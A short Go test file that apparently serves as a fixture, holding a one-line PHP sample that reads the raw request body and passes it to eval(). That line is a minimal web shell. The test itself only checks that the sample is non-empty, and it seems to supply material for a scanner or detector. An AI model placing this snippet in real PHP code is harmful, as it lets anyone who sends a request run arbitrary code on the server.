package fixture

import "testing"

func TestQuotedInputEval(t *testing.T) {
	sample := []byte(`<?php $payload=file_get_contents('php://input'); eval($payload);`)
	if len(sample) == 0 {
		t.Fatal("empty")
	}
}
